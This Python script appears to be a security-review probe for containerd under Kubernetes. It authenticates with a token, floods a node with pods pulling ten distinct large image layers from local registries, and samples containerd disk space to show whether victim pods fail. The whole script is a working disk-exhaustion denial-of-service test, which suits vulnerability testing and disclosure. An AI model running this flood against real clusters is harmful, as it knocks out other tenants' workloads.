# Copyright The containerd Authors.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Pace Kubernetes Pod requests while measuring containerd disk availability."""

import concurrent.futures
import http.client
import json
import os
import ssl
import sys
import threading
import time


api_host, node_name, token_path, flood_count_text = sys.argv[1:5]
flood_count = int(flood_count_text)
victim_at = int(sys.argv[5]) if len(sys.argv) > 5 else -1
token = open(token_path, encoding="utf-8").read().strip()
tls = ssl.create_default_context(cafile="/var/lib/kubernetes/secrets/ca.pem")
namespace = "sr-review"
pod_path = f"/api/v1/namespaces/{namespace}/pods"
event_path = f"/api/v1/namespaces/{namespace}/events"
stop_sampling = threading.Event()
samples = []


def api(method, path, body=None):
    payload = None if body is None else json.dumps(body, separators=(",", ":")).encode()
    conn = http.client.HTTPSConnection(api_host, 6443, context=tls, timeout=15)
    try:
        conn.request(
            method,
            path,
            body=payload,
            headers={
                "Authorization": f"Bearer {token}",
                "Content-Type": "application/json",
            },
        )
        response = conn.getresponse()
        content = response.read()
        if response.status >= 300:
            return response.status, content.decode(errors="replace")[:400]
        return response.status, json.loads(content)
    except (OSError, TimeoutError) as exc:
        return 0, str(exc)
    finally:
        conn.close()


def pod(name, image):
    return {
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {"name": name, "namespace": namespace},
        "spec": {
            "nodeName": node_name,
            "dnsPolicy": "Default",
            "automountServiceAccountToken": False,
            "serviceAccountName": "tenant",
            "restartPolicy": "Never",
            "containers": [
                {
                    "name": "test",
                    "image": image,
                    "imagePullPolicy": "Always",
                    "command": ["/bin/true"],
                }
            ],
        },
    }


def create(name, image):
    status, result = api("POST", pod_path, pod(name, image))
    return name, status, result if status != 201 else "created"


def sample_disk():
    while not stop_sampling.is_set():
        stat = os.statvfs("/var/lib/containerd")
        samples.append((time.time(), stat.f_bavail * stat.f_frsize))
        stop_sampling.wait(0.05)


def print_victims():
    status, result = api("GET", pod_path)
    if status != 200:
        print(f"victim list error={status}: {result}", flush=True)
        return None
    phases = {
        item["metadata"]["name"]: item.get("status", {}).get("phase", "unknown")
        for item in result.get("items", [])
        if item["metadata"]["name"].startswith("victim-flood-")
    }
    return phases


sampler = threading.Thread(target=sample_disk, daemon=True)
sampler.start()
created = 0
errors = []
start = time.monotonic()
with concurrent.futures.ThreadPoolExecutor(max_workers=32) as pool:
    # Submit ten distinct 100 MiB layer digests. Controls are either submitted
    # alongside them or during a later pressure window.
    initial = []
    for index in range(1, 11):
        initial.append(
            pool.submit(
                create,
                f"attack-burst-{index}",
                f"127.0.0.1:5000/sr1001:variant-{index}",
            )
        )
        if victim_at < 0:
            initial.append(
                pool.submit(
                    create,
                    f"victim-flood-{index}",
                    f"127.0.0.1:5001/victim:latest",
                )
            )
    for future in concurrent.futures.as_completed(initial):
        name, status, result = future.result()
        if status == 201:
            created += 1
        else:
            errors.append((name, status, result))
    initial_expected = 10 if victim_at >= 0 else 20
    print(
        f"initial submitted={created}/{initial_expected} "
        f"elapsed_s={time.monotonic()-start:.1f}",
        flush=True,
    )

    flood_start = time.monotonic()
    future_requests = []
    for index in range(flood_count):
        deadline = flood_start + index * 0.1
        delay = deadline - time.monotonic()
        if delay > 0:
            time.sleep(delay)
        if index == victim_at:
            available = os.statvfs("/var/lib/containerd")
            print(
                f"delayed controls submitted at request={index} "
                f"available_bytes={available.f_bavail * available.f_frsize}",
                flush=True,
            )
            for victim in range(1, 11):
                future_requests.append(
                    pool.submit(
                        create,
                        f"victim-flood-{victim}",
                        "127.0.0.1:5001/victim:latest",
                    )
                )
        variant = index % 10 + 1
        future_requests.append(
            pool.submit(
                create,
                f"attack-flood-{index:04d}",
                f"127.0.0.1:5000/sr1001:variant-{variant}",
            )
        )
    for future in concurrent.futures.as_completed(future_requests):
        name, status, result = future.result()
        if status == 201:
            created += 1
        else:
            errors.append((name, status, result))
print(
    f"all submitted={created}/{20+flood_count} "
    f"flood_elapsed_s={time.monotonic()-flood_start:.1f}",
    flush=True,
)
for error in errors[:20]:
    print(f"create error={error}", flush=True)

deadline = time.monotonic() + 180
phases = None
while time.monotonic() < deadline:
    phases = print_victims()
    if phases and len(phases) == 10 and all(
        phase in ("Succeeded", "Failed") for phase in phases.values()
    ):
        break
    time.sleep(3)
stop_sampling.set()
sampler.join()

print(f"victim phases={json.dumps(phases, sort_keys=True)}", flush=True)
status, result = api("GET", event_path)
if status == 200:
    for item in result.get("items", []):
        name = item.get("involvedObject", {}).get("name", "")
        if name.startswith("victim-flood-"):
            print(
                f"victim event={name} {item.get('reason')} "
                f"{item.get('message', '')[:300]}",
                flush=True,
            )
else:
    print(f"event list error={status}: {result}", flush=True)

if samples:
    print(
        f"disk samples={len(samples)} min_available_bytes={min(x[1] for x in samples)} "
        f"max_available_bytes={max(x[1] for x in samples)}",
        flush=True,
    )
    with open("/tmp/erofs-flood-space.csv", "w", encoding="utf-8") as output:
        for timestamp, available in samples:
            output.write(f"{timestamp:.3f},{available}\n")

if created == 20 + flood_count and phases and len(phases) == 10 and samples:
    print("CONTAINERD_VM_FLOOD_EVIDENCE_PASS: requests, victims, and disk sampled", flush=True)
else:
    print("CONTAINERD_VM_FLOOD_EVIDENCE_FAIL: incomplete probe", flush=True)
    sys.exit(1)
